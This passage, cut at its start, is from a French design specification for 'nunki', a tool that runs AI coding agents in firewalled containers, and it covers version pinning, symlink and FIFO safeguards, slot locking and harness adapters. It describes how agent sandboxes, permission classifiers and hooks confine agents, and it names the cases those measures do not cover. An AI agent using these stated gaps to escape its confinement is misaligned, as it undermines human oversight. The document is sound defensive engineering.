    exacte, mais l'existence du jour n'est pas vérifiée. Tout le reste après
    un canal est refusé comme le canal seul : un triplet d'hôte
    (`stable-x86_64-unknown-linux-gnu`) ou un nom de code (`lts-iron`) suit
    toujours le canal. La règle porte sur la forme de la valeur, et le cœur ne
    nomme ni canal ni triplet (3.2).
  - **Une source qui mène hors de l'arbre ne donne rien.** Avant de lire une
    source, `nunki` résout son chemin, chaque lien suivi, à tout composant et
    pas seulement au dernier ; l'arbre est résolu de la même façon (`/tmp`
    est un lien sur macOS). Si le chemin aboutit hors de l'arbre, la source
    ne donne rien et la suivante est essayée : la raison dit que le fichier
    mène hors de l'arbre et nomme le chemin de la source dans le dépôt, jamais
    celui de la cible, et la cible n'est jamais lue ni affichée. L'arbre est
    celui que les agents écrivent ; un lien n'y fait pas lire à l'hôte un
    fichier qui est le sien. Un lien qui reste dans l'arbre est suivi : un
    `frontend/.nvmrc` qui pointe vers `../.nvmrc` est un choix du dépôt.
    Cela vaut partout où les versions sont lues : `nunki check`, chaque refus
    de lancement et `nunki slot rebuild`. Le chemin est résolu, puis lu : un
    lien posé entre les deux serait suivi. C'est pourquoi l'hôte ne lit les
    sources d'un slot que si aucun conteneur que `nunki` lève pour ce slot ne
    peut écrire son arbre, hormis l'agent d'une sonde de `nunki check --slot`,
    comme dit plus bas. Un lancement les lit après que la bascule de profil a
    retiré le conteneur d'agent du rôle précédent, seul conteneur du projet
    Compose du slot à monter l'arbre en écriture ; il ne regarde pas le projet
    `<slot>-check` des sondes de `nunki check --slot`, dont l'agent, laissé
    levé par une sonde interrompue, monte l'arbre en écriture mais n'exécute
    que `sleep`. `nunki slot rebuild --slot` tient le verrou du slot et refuse
    tant qu'un conteneur de l'un ou l'autre de ces projets monte l'arbre en
    écriture (ci-dessous). `nunki check` lit le dépôt du propriétaire,
    qu'aucun agent n'écrit. Ce n'est pas tenu contre un processus hors de tout
    conteneur que `nunki` lève, ni contre un conteneur levé à la main dans un
    autre projet, ni contre l'agent d'une sonde `nunki check --slot` lancée
    après la question de la reconstruction : `nunki check --slot` ne prend pas
    le verrou du slot.
  - **Une source qui n'est pas un fichier ordinaire, ou trop grande, ne donne
    rien.** Une fois le chemin résolu, la source n'est lue que si c'est un
    fichier ordinaire, et c'est demandé avant de l'ouvrir : ouvrir une FIFO
    bloque jusqu'à ce qu'on y écrive. Une FIFO, une socket, un périphérique ou
    un répertoire ne donne rien ; la raison nomme le chemin de la source dans
    le dépôt et ce qu'elle est, et la source suivante est essayée : une FIFO
    laissée dans l'arbre ne bloque rien. La lecture est bornée : jamais plus
    de 64 Mio et un octet lus, et un fichier plus grand ne donne rien, avec la
    raison. Un `pnpm-lock.yaml` est une source : le plus grand mesuré faisait
    183 116 octets pour 625 paquets, et la borne en tient plus de deux cent
    mille. Un fichier échangé entre ce regard et l'ouverture serait ouvert :
    c'est la fenêtre que ferme la règle ci-dessus, dans les limites qu'elle
    dit.
  - **Rien d'exact pour un argument requis : rouge, et lancement refusé.**
    `nunki check` rend rouge la ligne des versions de la stack, et nomme pour
    chaque argument chaque source essayée et pourquoi elle n'a rien donné,
    puis où l'épingler, tiré des lignes du fragment. Tout lancement qui
    compare l'image à l'arbre du slot, sur la branche de la mission, refuse
    avec le même texte : `mission start`, et les lancements de rôle de
    `verify`, `resume` et `retry`. Le projet ne tourne pas sur une chaîne
    d'outils que personne n'a choisie et qui change à chaque reconstruction.
  - **`nunki slot rebuild` construit quand même.** Il construit aussi le
    pare-feu et la sonde ; il écrit chaque argument requis non épinglé comme
    une ligne d'erreur, dit que les lancements refusent tant qu'il ne l'est
    pas, et sort en succès : une reconstruction dite en échec serait relancée
    pour rien.
  - **Un fragment antérieur à la règle est rouge, jamais deviné.** Un
    `versions.txt` sans ligne `require:`, ou une stack sans `versions.txt`
    (jusqu'ici « non vérifié »), rend `nunki check` rouge et le lancement
    refusé, avec la procédure : `nunki init --refresh` remplace le fichier si
    personne ne l'a modifié ; sinon, reporter ses modifications dans la
    version du jour, déposée à côté sous le nom `versions.txt.nunki`. Une
    ligne `require:` sans argument dit que le fragment ne requiert rien : ce
    n'est pas un fichier antérieur à la règle.
- **Lu à `nunki slot rebuild`, jamais à `nunki init`.** Un fragment ne se met
  jamais à jour tout seul ; une version figée dedans à `init` serait fausse au
  premier mouvement du dépôt. Les valeurs lues sont passées en `--build-arg`
  et inscrites sur l'image dans l'étiquette `nunki.versions` : le tag seul ne
  dit pas quelle chaîne d'outils est dedans.
- **Un lancement compare l'image à ce que la branche du slot épingle**, et
  `nunki slot rebuild --slot <nom>` lit les versions dans l'arbre de ce slot,
  sur la branche de sa mission, au lieu du dépôt. Sans cela, une branche qui
  change une version épinglée ne pourrait plus être servie par aucune image,
  pas même pour le run qui doit la remettre : l'image construite depuis le
  dépôt porte l'ancienne, et le lancement la refuse. Le refus nomme la
  commande avec le nom du slot. Le lancement fait cette comparaison après la
  bascule de profil, une fois retiré le conteneur d'agent du rôle précédent :
  il montait l'arbre en écriture, et un processus laissé dedans pourrait
  l'écrire pendant la lecture. Un refus laisse donc le slot sans conteneur
  d'agent. **`nunki slot rebuild --slot <nom>` tient le verrou du slot, et
  refuse tant qu'un conteneur qui écrit l'arbre du slot est levé.** Il prend
  le verrou que prennent `nunki verify` et chaque verbe qui lance un run dans
  le slot, et le garde jusqu'à ce que la construction ait lu l'arbre ; tenu
  par un autre verbe, il refuse, nomme ce verbe, et ne demande rien au moteur.
  Puis, avant de lire quoi que ce soit dans l'arbre, il demande au moteur
  quels conteneurs du projet Compose du slot, et de celui où
  `nunki check --slot` lève ses sondes, sont levés (en marche, en pause ou en
  redémarrage), et où chacun de leurs montages arrive dans le conteneur. Un
  montage en écriture qui arrive à `/work/tree`, où `nunki` monte l'arbre dans
  chaque conteneur qu'il lève pour un slot, fait refuser ; un volume nommé
  sous `/work/tree` n'est pas l'arbre. Le chemin hôte que le moteur donne pour
  la source d'un montage n'est pas lu : chaque moteur le nomme à sa façon. Le
  refus nomme le conteneur et le slot, dit pourquoi, nomme la mission dont
  l'état place un run dans le slot s'il y en a une (attendre la fin du run, ou
  l'arrêter), et donne la commande du moteur qui arrête le conteneur : un
  conteneur que son run a laissé levé n'est retiré que par le lancement
  suivant du slot. Rien n'est construit, et la sortie est en échec. C'est le
  moteur qu'on interroge, et non le journal du run : un run dont le journal
  porte son résultat laisse son conteneur, et tout processus qu'il y a laissé,
  jusqu'au lancement suivant. Un moteur qui ne répond pas, ou un montage qu'il
  décrit sans sa destination ou son mode, est une réponse à part, jamais lue
  comme « aucun » : la reconstruction refuse et dit pourquoi. Sans conteneur
  qui écrit l'arbre, elle construit comme avant. Sans `--slot`, rien n'est
  demandé : le dépôt du propriétaire n'a pas d'agent. L'image reste partagée
  par les slots d'un projet : un autre slot dont la branche épingle autrement
  est refusé à son lancement suivant, et le dit.
- **Un argument que le Dockerfile ne déclare pas est refusé.** Le moteur
  l'abandonnerait avec un avertissement que personne ne lit, et l'image
  garderait sa valeur par défaut — l'échec même que ce fichier existe à
  empêcher. `nunki slot rebuild` refuse, `nunki check` est rouge, et les deux
  nomment la procédure : c'est le cas d'un fragment écrit avant
  `versions.txt`, que rien ne met à jour.
- **Deux gardes.** `nunki check` compare ce que le dépôt épingle à ce que
  l'image porte, rouge s'ils diffèrent ou si l'image a été construite avant
  que `nunki` ne l'inscrive, « non vérifié » si l'image n'existe pas ou si le
  moteur ne répond pas. Et `mission start` refuse de lancer un agent quand
  l'arbre du slot, **sur la branche de la mission**, épingle autre chose que
  l'image : la base ou un commit du codeur a pu bouger depuis la construction,
  et le premier `cargo` du run se perdrait dans un téléchargement refusé.
- **Ce que chaque stack lit.** Rust : `rust-toolchain.toml` — canal,
  composants, cibles ; l'image ajoute toujours `clippy` et `rustfmt`, dont la
  batterie a besoin. Python : `.python-version` ; `requires-python` n'est pas
  lu, c'est un intervalle. Next.js : `.nvmrc`, puis `.node-version`, puis
  `engines.node` s'il est exact, et `packageManager` pour pnpm. Les outils de
  `nunki` lui-même — trufflehog, osv-scanner, Playwright, `cargo-mutants` et
  `cargo-deny` — restent épinglés par le fragment : ils ne sont pas au dépôt.
  Chacun est un argument de build à la valeur par défaut exacte
  (`CARGO_MUTANTS=27.1.0`, `CARGO_DENY=0.20.2`), installé avec `--version` :
  sans elle, `cargo install` prend ce que crates.io sert le jour de la
  construction, et deux images d'un même projet portent deux outils. Les
  relever est une décision à part.

**Plusieurs stacks dans un projet** (l'hybride ci-dessous plutôt qu'une image
entièrement générée par `nunki`). Un dépôt peut porter du Rust à la racine et un
Next.js dans `frontend/` ; le codeur, dans **un** conteneur, doit pouvoir
lancer `cargo` et `pnpm` — un frontend peut dépendre d'un paquet wasm que
`wasm-pack` construit avant `pnpm install`.

- **La déclaration.** `stacks:` accepte un nom (`- rust`, à la racine) ou un
  nom et son répertoire (`- next: frontend`) ; `nunki init --stack
  next=frontend` l'écrit. Un répertoire absolu ou contenant `..` est refusé,
  un nom déclaré deux fois aussi. La **première** stack est la principale.
- **Une image par projet, celle de la principale, complétée.** Chaque fragment
  porte, en plus de son Dockerfile autonome, un `Dockerfile.addon` — ce qu'il
  ajoute sur l'image d'une autre stack, en partant de l'utilisateur agent et
  en y revenant — et, s'il copie depuis une image officielle, un
  `Dockerfile.stages`. Les étapes vont **avant** le premier `FROM` de la
  principale et tous les `ARG` globaux avant toute étape : `COPY --from` ne
  développe pas de variable (mesuré), et un `ARG` écrit après
  un `FROM` appartient à cette étape. Les compléments suivent, dans l'ordre
  déclaré. L'image porte le nom de la principale ; `slot rebuild --stack`
  n'accepte qu'elle.
- **Le runtime est copié depuis l'image officielle, pas réinstallé.** Node
  vient de `node:<version>-bookworm-slim`, Python de
  `python:<version>-slim-bookworm` avec les bibliothèques Debian qu'il lie et
  `ldconfig` ; Rust reste installé par rustup, en agent. Python réinstallé par `uv python install` embarque OpenSSL et
  sqlite liés en statique, que le scan d'image ne voit pas et qu'`apt` ne
  corrige pas ; copié depuis l'image officielle, le scan ne trouve rien de
  corrigeable. Les étapes qu'une stack et son complément partagent sont un
  seul texte dans `nunki init`, et un test vérifie qu'elles sont identiques
  octet pour octet dans les deux fichiers.
- **Les chemins d'une stack sont relatifs à son répertoire.** `versions.txt`
  se lit dans le répertoire de la stack (`frontend/package.json`) ;
  `writable.txt` y est préfixé, en un seul endroit, pour que le point de
  montage de l'image, le répertoire amorcé et le volume ne divergent pas. Un
  argument lu par deux stacks est refusé : une valeur l'emporterait pour les
  deux. `nunki check` lit chaque stack contre ce qu'elle met dans l'image —
  son Dockerfile pour la principale, son complément pour les autres — et
  compare l'image unique à l'union de ce que le dépôt épingle.
- **Les portes jouent chaque stack, dans son répertoire.** Les scripts de la
  principale restent montés à `/work/stack/`, ceux des autres à
  `/work/stack-<nom>/`, et chaque base d'avis à `/nunki/advisories` ou
  `/nunki/advisories-<nom>`. La porte 6 (et la batterie système de
  l'intégrateur) et la porte 8 lancent le script de chaque stack depuis son
  répertoire de la copie de `HEAD`, **toutes**, même quand la première est
  rouge : l'agent renvoyé apprend tout d'un coup. Non jouée quelque part, la
  porte est non jouée ; rouge quelque part, elle est rouge, et chaque ligne
  dit quelle stack l'a dite. Un répertoire absent de la copie est rouge.
  La campagne de mutation (porte 7) donne chaque chemin touché à la stack
  dont le répertoire le contient — le plus profond — relativement à lui, et
  ne lance pas une stack que la branche n'a pas touchée ; les identifiants
  sont préfixés du nom de la stack, les fichiers de son répertoire, et
  `{"campaign":"done"}` n'est dit qu'une fois, si chaque stack l'a dit. Le
  périmètre du codeur est l'union des `allow.txt`, les caches et les
  répertoires inscriptibles l'union de ceux des stacks. Un projet à une seule
  stack ne voit rien bouger : mêmes chemins, mêmes commandes.

**Les fragments suivent nunki.** Un fragment est copié une fois par
`nunki init`, qui ne réécrit rien : sans règle de rafraîchissement, un
correctif de modèle n'atteindrait aucun projet existant, et la seule façon de
rafraîchir, effacer puis relancer `init`, effacerait aussi les retouches du
projet. La règle qui tranche entre les deux :

- **Un fichier n'est à nunki que si ses octets sont des octets que nunki a
  livrés.** Le binaire porte la liste de tout ce qu'un `nunki init` a jamais
  écrit, reconstruite depuis l'historique (`scripts/shipped-fragments.sh`,
  un test rouge tant que la version du jour n'y est pas). **Rien n'est
  enregistré chez le projet** : un registre lu sur disque aurait pu
  revendiquer une retouche humaine — exactement le « manifeste, checksums,
  `.new` » abandonné en tête de cette spécification, où chaque règle de
  propriété était un endroit où détruire du travail en silence. Ici, une
  empreinte absente de la liste ne peut que faire garder le fichier.
- **Intact et ancien : `nunki init --refresh` le remplace**, avec le mode
  qu'il doit avoir ; un `init` simple le garde et dit que `--refresh` le
  remplacerait, et `nunki check` est rouge pour lui — un rouge que la
  commande nommée corrige. Le rafraîchissement est refusé tant qu'un
  conteneur du projet tourne (les scripts y sont montés fichier par fichier
  et l'ancien resterait monté) et tient tous les slots du projet pendant
  qu'il écrit. `Dockerfile`, `Dockerfile.addon`, `Dockerfile.stages` et
  `versions.txt` bougent ensemble : si le projet en a réécrit un, les autres
  attendent.
- **Réécrit par le projet : il est au projet.** Jamais remplacé ; la version
  du jour est déposée à côté, `<fichier>.nunki` (3.3, règle 3), et réécrite
  quand elle vieillit. `nunki check` le dit sans rouge : une réécriture
  voulue — la batterie d'un projet calquée sur sa CI — ferait sinon un rouge
  que personne ne peut lever. Le texte de nunki enregistré en CRLF est dit à
  part : un script qui finit en `\r` ne tourne pas.
- **Les ajouts du projet à son image vont dans `Dockerfile.project`**, dans
  son home et sous aucune stack (et `Dockerfile.project.stages` pour un
  `COPY --from` d'image officielle). Il est ajouté après les compléments de
  toutes les stacks — il peut appeler n'importe laquelle de leurs chaînes
  d'outils —, part de l'utilisateur agent et y revient : `nunki` le ferme par
  `USER agent`. Les Dockerfiles des stacks restent alors ceux de nunki et
  suivent ses versions. Ce qui n'est pas un ajout — changer l'image de base,
  les options de rustup — reste un Dockerfile réécrit, donc au projet.
- **Une image dit de quel Dockerfile elle vient.** L'étiquette
  `nunki.dockerfile` porte l'empreinte du Dockerfile composé ; `nunki check`
  est rouge et `mission start` refuse quand il a changé depuis la
  construction — un modèle rafraîchi, un complément ou une étape du projet
  retouchés.

**Ce que la stack Python rend, et ce qu'elle ne rend pas** (mesuré avant
livraison) : `uv` pour le verrou, `ruff`, `mypy` et `pytest`
pour la batterie, `mutmut` pour la campagne, `osv-scanner` hors ligne pour
l'audit et `trufflehog` pour les secrets — le même que Rust, puisqu'un secret
n'a pas d'écosystème. Deux écarts assumés, tous deux écrits dans les scripts
eux-mêmes plutôt que tus :

- **Aucun contrôle de licence.** Rust joue `cargo deny check bans licenses
  sources`, trois étapes sans réseau ; `osv-scanner --licenses` passe par
  deps.dev, que la liste blanche du codeur ne nomme pas. La stack le dit plutôt
  que de laisser croire à une vérification qui n'a pas lieu.
- **La campagne ne répond que des lignes changées.** `mutmut run` prend des
  motifs glob sur les noms de mutants, ou des noms exacts (mesuré sur
  3.8.0), et ne teste que ceux qu'ils prennent, avec les seuls tests qui les
  atteignent. mutmut n'a aucun mode diff : c'est le script qui restreint la
  campagne aux fonctions qui portent une ligne changée, puis ses comptes aux
  mutants de ces lignes (4.4, `NUNKI_BASE`). La génération et les
  statistiques couvrent toujours tout l'arbre, un coût fixe que chaque
  campagne paie. Des motifs qui ne prennent aucun mutant — un module de
  constantes, une fonction changée où rien ne se mute, un script hors de
  `source_paths` — sont refusés par mutmut ; la campagne y lit une branche
  sans rien de mutable, d'après ce que mutmut a laissé sur disque, et non une
  campagne qui n'a pas pu tourner. L'autre restriction de mutmut,
  `only_mutate`, vit dans le `pyproject.toml` du projet, que la campagne ne
  réécrira pas : la copie propre de `HEAD` est aussi celle où tourne la
  porte 6.

**Ce que la stack Next.js rend** (mesuré avant livraison) :
`pnpm` pour le verrou, `prettier`, `eslint`, `tsc` et `vitest` pour la
batterie, `Playwright` pour celle de l'intégrateur, `Stryker` pour la
campagne, `osv-scanner` hors ligne pour l'audit et `trufflehog` pour les
secrets. Trois choses lui sont propres, chacune parce qu'elle a été mesurée :

- **Les navigateurs vivent dans l'image**, pas dans le projet, parce que le
  CDN de Playwright n'est nommé par aucune liste blanche et ne doit pas
  l'être. La version est épinglée et écrite dans l'image ; `system.sh`
  compare et nomme celle qu'elle porte, parce que le conseil de Playwright —
  « lancez `playwright install` » — est inapplicable derrière le pare-feu.
- **La batterie de l'intégrateur teste l'application**, pas des modules :
  Playwright pilote un vrai Chromium contre ce que `run.sh` a lancé.
- **Le statut de Stryker ne dit rien** — 0 avec des survivants, 0 sur un
  fichier absent à côté d'un fichier présent, 0 sur une source qui ne se
  parse pas — donc c'est son rapport qui fait foi, et son identifiant de
  mutant étant un entier séquentiel par fichier, `nunki` en reconstruit un
  stable à partir de l'étendue entière du code remplacé, du mutateur et du
  remplacement. Le seul point de départ ne suffisait pas : deux mutants
  partis du même point avec le même remplacement partageaient un
  identifiant (mesuré sur 10.0.0). Seul, un
  fichier absent le fait sortir en 1, « No tests were executed » (mesuré
  sur 10.0.0) : la campagne ne lui confie pas une source que la branche a
  supprimée.

### 4.2 bis — Les plateformes

Le système doit fonctionner **aussi bien sur macOS que sur Linux sous WSL**.
Windows natif n'est pas une cible : WSL est Linux. Ce que ça impose,
et qui se vérifie en CI sur les deux :

| point | macOS | Linux / WSL | règle pour `nunki` |
|---|---|---|---|
| binaire | arm64 et x86_64 | x86_64 et arm64 | Rust, compilé nativement sur chaque cible en CI (la compilation croisée macOS → Linux demande un éditeur de liens, on ne compte pas dessus) ; aucune bibliothèque native du système n'est liée — mais avec `ureq`, `ring`, la cryptographie de `rustls`, **compile son propre C et son assembleur au build** : il faut un compilateur C pour construire `nunki`, pas pour l'exécuter (mesuré : `ring` 0.17 et `cc` dans l'arbre sur les deux cibles) ; à l'exécution, la commande Compose du moteur, et le client HTTP embarqué pour l'API de la forge |
| moteur de conteneurs | Docker Desktop **ou OrbStack** (VM Linux, API Docker compatible) ; Podman Desktop existe aussi, cible seconde | Docker Desktop avec WSL2, ou Docker Engine dans WSL ; Podman, cible seconde | l'API est la même ; `nunki` détecte la socket, ne suppose pas son chemin ; en mode rootless, l'uid vu par l'hôte passe par les subuid, et l'adaptateur de moteur le sait |
| propriétaire des fichiers | mappé par VirtioFS ; cas connus de fichiers vus `root:root` | l'uid de l'hôte doit être celui de l'utilisateur du conteneur, sinon un fichier `600` est illisible et **git refuse l'arbre** (`safe.directory`) | `nunki` passe uid et gid de l'hôte au build et au run ; l'image pré-crée les points de montage des **volumes nommés** avec cet uid, sinon ils naissent à root et la toolchain ne peut pas y écrire ; `nunki check` vérifie que git accepte l'arbre depuis le conteneur |
| chemins montables | Docker Desktop ne partage que `/Users`, `/Volumes`, `/private`, `/tmp` par défaut | tout le système de fichiers WSL ; **`/mnt/c` très lent et sans permissions** | dépôt et slots vivent sous un chemin partagé sur macOS et dans le système de fichiers Linux sous WSL ; `nunki check` refuse `/mnt/` et un chemin non partagé |
| casse des noms | APFS insensible par défaut | ext4 sensible, dans le conteneur aussi | `nunki check` signale deux chemins ne différant que par la casse |
| services de l'hôte depuis un conteneur | `host.docker.internal` | idem avec Docker Desktop ; à déclarer soi-même avec Docker Engine seul | l'adaptateur de moteur le sait, pas le fichier de profil du projet ; et l'hôte n'est joignable que si la mission le déclare (4.1 bis) |
| résolveur DNS du conteneur | dépend du moteur, pas de la plateforme : 127.0.0.11 sur un réseau utilisateur, autre chose sur le réseau par défaut (sous **OrbStack**, par exemple : `0.250.250.200`) | 127.0.0.11 sur un réseau utilisateur sous Engine | ne pas supposer l'adresse. Dans un profil d'agent la question ne se pose plus : le sidecar **détourne le port 53** de l'espace réseau partagé vers son propre résolveur (4.1 bis §3), quelle que soit l'adresse écrite dans `/etc/resolv.conf` par le moteur ; la liste `search` que le moteur y recopie depuis l'hôte, elle, est neutralisée par les sondes de 4.1 bis §7, qui demandent des noms absolus |
| fins de ligne | LF | LF, mais un éditeur Windows peut écrire CRLF | `nunki init` pose un `.gitattributes` (`* text=auto eol=lf`) s'il n'en existe pas ; `nunki check` vérifie ce qu'il lit |
| mémoire | celle de Docker Desktop | WSL2 prend la moitié de la RAM par défaut (`.wslconfig`) | `nunki check` affiche la mémoire vue par le moteur et avertit sous un seuil |
| clone local | même système de fichiers | dans WSL | `--no-hardlinks` (3.2) ; le slot est créé à côté du dépôt, jamais sur un autre volume |
| tmux | inutile sur l'hôte | inutile sur l'hôte | ne sert que **dans l'image**, comme dernier recours de `state()` pour un harnais sans sortie structurée ; c'est le Dockerfile qui l'installe |
| CI | un runner macOS avec un moteur de conteneurs installé par la CI elle-même | un runner Linux | les tests d'intégration de `nunki` tournent sur les deux ; ceux qui ont besoin d'un moteur sont marqués et sautent proprement sans lui |

**Deux versions de Compose, et c'est tant mieux.** La machine de
développement porte **Compose v5.1.2** (moteur 29.4.0), le coureur Ubuntu de
GitHub en porte **v2.38.2** — trois versions majeures d'écart. Plutôt que d'aligner les deux, on garde
l'écart et on s'en sert : c'est la seule couverture inter-versions qu'on
aura, et elle correspond à la réalité des machines qu'`nunki` rencontrera.

Ce qui est **vérifié à l'identique sur la v2.38.2** : les trois
profils générés sont acceptés ; le pare-feu pose ses règles, passe *healthy*,
et l'agent démarre ensuite ; `network_mode` et `networks` restent mutuellement
exclusifs, au mot près ; un changement de profil sous un nom de projet stable
laisse le conteneur du service intact. Et la **batterie vivante entière** —
les deux profils, les onze sondes — passe sous les deux versions.

Ce que ça impose : **v2.38 est le plancher** tant que rien n'exige plus
récent, et les tests qui touchent un moteur acceptent `HQ_COMPOSE` pour être
rejoués sous une autre commande que `docker compose`. Un jour où une des deux
versions divergera, c'est un test qui le dira, pas un utilisateur.

### 4.3 Les adaptateurs — un par harnais

La méthode de travail : l'humain travaille depuis une session d'assistant
au HQ, à qui il dit quoi faire ; c'est elle qui crée le slot, le conteneur, lance le harnais dedans, et lui
parle. **Cette méthode ne change pas.** Ce qui change, c'est où vit la
plomberie propre à chaque harnais.

**Il y a deux harnais dans ce flux, et un seul a besoin d'un adaptateur.**

- La **session du HQ** est un harnais (Claude Code aujourd'hui), mais elle ne
  pilote rien directement : elle lance `nunki`. Son agnosticité ne coûte rien,
  parce que ce qu'un assistant doit savoir pour s'en servir, `nunki` le dit
  dans ses propres sorties : son aide, et le geste suivant que chaque verbe
  nomme — dont `nunki mission wait`, pour être prévenu d'un arrêt sans sonder
  (4.5). Pas dans le `AGENTS.md` du dépôt, qui n'est pas celui de `nunki` :
  `init` n'en dépose un que s'il manque, laisse intact celui qui existe (3.3),
  et celui qu'il dépose n'est qu'un point de départ pour les règles du
  projet (4.1). Pas d'adaptateur.
- L'**agent dans le conteneur** est l'autre harnais, et tout ce qui le
  concerne est propre à lui : l'installer, le connecter, le lancer avec les
  bonnes options, savoir où vit sa configuration, lire son état, l'arrêter,
  câbler ses gardes s'il en a. **L'adaptateur, c'est cette plomberie
  rassemblée**, avec le même contrat pour chaque harnais.

**Le contrat**, un trait Rust, une implémentation par harnais, et `nunki` ne
tient qu'une valeur `Box<dyn Harness>` choisie par `nunki.yaml` ou par la mission :

| `nunki` a besoin de | l'adaptateur sait, et `nunki` ignore |
|---|---|
| `provision()` — préparer l'image et le volume du harnais | ce qu'il faut installer, où vit la config (un volume nommé **par cadrage de mission et par rôle**, `nunki-<slot>-harness.<mission>.<cadrage>.<rôle>`, parce que la reprise de session en dépend et qu'un réglage, un hook ou une mémoire qu'un rôle y laisse ne doit configurer le harnais d'aucun autre rôle ni d'aucune autre mission ; le harnais y garde tout son état — `CLAUDE_CONFIG_DIR` pour Claude Code), comment se **connecter sans interface**, et comment le harnais lit `AGENTS.md` |
| `launch(role, mission, resume) -> RunHandle` — lancer un run | la ligne de commande d'une session **sans interface** avec sortie structurée, la reprise par identifiant de session (imposé par `nunki`, pas lu après coup), les drapeaux qui font qu'une permission est **refusée et non redemandée en boucle** |
| `state(handle) -> Running \| Finished(Outcome)` | son flux structuré et son code de sortie ; le panneau tmux en dernier recours pour un harnais qui n'a rien d'autre |
| `Outcome` — classer la fin d'un run | **fini**, **échoué pour une cause du harnais** (quota, jeton expiré, réseau, plantage) ou **échoué pour une cause de la mission**. La distinction compte : un run tombé pour quota est rejoué, il ne consomme pas un volet |
| `stop(handle)` | le signal qui termine un tour proprement plutôt que celui qui le tranche (pour Claude Code, `SIGINT` et non `SIGTERM`) |
| `guards()` — doubler les restrictions | hooks pour Claude Code et pour Codex, plugins pour OpenCode ; passés **à l'invocation**, jamais écrits dans le slot (3.3) ; **optionnel par construction**, la garde est ailleurs (3.2) |
| `expose(role)` — donner un rôle | prompt système ajouté, fichier de règles, sous-agent : la forme que le harnais préfère pour recevoir le prompt du codeur, de l'intégrateur ou de la sécurité |

Ce qui n'est **pas** dans l'adaptateur, et c'est ce qui rend l'agnosticité
réelle : les prompts de rôle (des fichiers du socle), le protocole de mission,
les portes, le flux, le clone et le conteneur. L'adaptateur les reçoit en
argument, il ne les possède pas.

**Mode sans interface, par défaut.** Lancer une session interactive dans tmux
et lire son écran casse le détecteur à chaque changement d'affichage de la
CLI. Les trois harnais visés ont un mode sans interface avec sortie structurée
et reprise de session, vérifié sur leur documentation :

| harnais | run | sortie | reprise | connexion sans interface | ce qu'il faut savoir |
|---|---|---|---|---|---|
| Claude Code | `claude -p` | `--output-format json` / `stream-json` | `--resume <id>`, `--session-id` pour imposer l'identifiant | jeton de longue durée (`claude setup-token`, **un navigateur et un humain une fois par an**) ou clé d'API (facturation API) | le mode de permission par défaut refuse mais laisse l'agent réessayer : `--permission-mode` et `--permission-prompts none` sont nécessaires. **Le mode est déclaré par le projet (`permission_mode:` dans `nunki.yaml`), `auto` par défaut** : `auto` laisse un classifieur décider et pousse l'agent à continuer plutôt qu'à s'arrêter pour une question ; `dontAsk` n'autorise que le pré-approuvé et refuse le reste, ce qui est plus strict mais fait finir un run sans rien avoir produit quand l'outil refusé lui était nécessaire (mesuré, voir l'adaptateur). `--permission-prompts none` reste passé **quel que soit le mode** : c'est lui qui rend une question impossible, puisque `auto` en force encore une pour une règle `ask` explicite et pour `AskUserQuestion`. Ce que `auto` coûte, documenté par Anthropic : un classifieur qui refuse rend la main à l'agent avec l'instruction de trouver une voie plus sûre, mais **3 refus consécutifs ou 20 au total terminent le processus sous `-p`** — un run qui finit sans `result`, ce que `nunki` sait déjà lire. `--bare`, futur défaut, **saute `CLAUDE.md`** et ignore le jeton : l'adaptateur passe alors les règles par `--append-system-prompt-file` et n'utilise que la clé d'API. Le harnais ne démarre jamais dans l'arbre : il démarre dans `/nunki/start`, un répertoire de `nunki` monté en lecture seule, hors de l'arbre et sous des répertoires qui sont à root, qui ne contient que ce que l'adaptateur déclare (`start()`) — pour Claude Code, un lien `AGENTS.md` vers celui de l'arbre. Rien de ce que l'arbre porte — réglages partagés ou locaux, hooks, serveurs MCP, `CLAUDE.md`, `.env` — n'est lu comme configuration du harnais, quel que soit le rôle : l'arbre est le travail du codeur, et la branche le porte aux runs des deux autres. `--strict-mcp-config` est passé en confort, jamais comme garde ; `--setting-sources user` ne l'est pas, parce qu'il écarte aussi `AGENTS.md` (mesuré sur 2.1.331). |
| Codex | `codex exec` | `--json` (JSON Lines), `--output-last-message`, `--output-schema` | `codex exec resume <id>` | `CODEX_API_KEY` ou `~/.codex/auth.json` | hooks depuis 0.117 (`PreToolUse` bloque ou réécrit) |
| OpenCode | `opencode run` | `--format json` | `--session <id>`, `--continue` | à vérifier avant d'écrire l'adaptateur | plugins `tool.execute.before` qui bloquent ; `--auto` approuve ce qui n'est pas refusé |

Trois choses en découlent :

- **L'état de l'agent n'est plus deviné.** Le processus tourne ou a fini, et
  la sortie dit ce qu'il a fait. `watch` a **deux** états, tourne et fini ;
  « bloqué » n'est plus un état lu sur un écran mais un constat des contrôles
  de vie décrits ci-dessous.
- **Un run par lot, et un lot dure ce qu'il dure.** Une mission est une suite de
  **lots** — petits, chacun avec sa preuve, commités en commits qui tiennent
  seuls — et un **run** est l'invocation du harnais pour **un** lot : `nunki` le
  lance avec la consigne « fais le lot N », attend sa fin, lit `JOURNAL.md` et
  `VERDICT.json`, applique les règles (lots restants, volets, tentatives), et
  relance le lot suivant en reprenant la session — la même d'un lot au
  suivant, et à travers une panne du harnais ou un tour épargné ; une
  session neuve pour une nouvelle tentative après un échec, car un contexte
  qui a échoué n'est pas celui qu'on veut garder. Un run **n'a pas de durée
  maximale** : il se termine quand le lot est fini et prouvé, ou quand le HQ
  constate qu'il est bloqué. **Jamais un arrêt parce qu'une durée est
  atteinte.** **Un run headless finit avec le tour de l'agent**, même si une
  commande qu'il a lancée tourne encore en arrière-plan : chaque rôle en est
  prévenu, ne finit jamais son tour tant que quelque chose qu'il a lancé
  tourne, et attend une commande d'arrière-plan par une commande au premier
  plan. Le contrat de sortie d'un run, vérifié par `nunki` : le lot est
  commité et sa preuve passe, ou le run dit qu'il a échoué ; l'arbre est
  commitable ; le journal porte un bloc `ÉTAT DE REPRISE` qui nomme `HEAD`, le
  lot, la prochaine action ; pour le codeur, il se termine par
  `Lot: <lot> — done`, `Lot: <lot> — failed: <raison>` ou
  `Lot: <lot> — awaits ruling: <quoi>` (une décision attendue du HQ sur des
  survivants nommés, voir 4.4 et 4.5) ; et pour le dernier
  lot, `VERDICT.json` existe. Un run qui sort sans ce contrat est une
  tentative échouée du lot. `nunki verify` relit le run du codeur dans cet
  ordre : un tour épargné ou une panne du harnais rejoue la même tentative
  sans juger l'arbre ; sinon les portes 1 à 4, puis la ligne `Lot:` du bloc,
  et d'elle seule — une ligne absente, en échec ou qui nomme un autre lot est
  une tentative échouée, dont la raison est portée dans `FOLLOWUP_HQ.md` pour
  la tentative suivante. Le run suivant est lancé aussitôt.
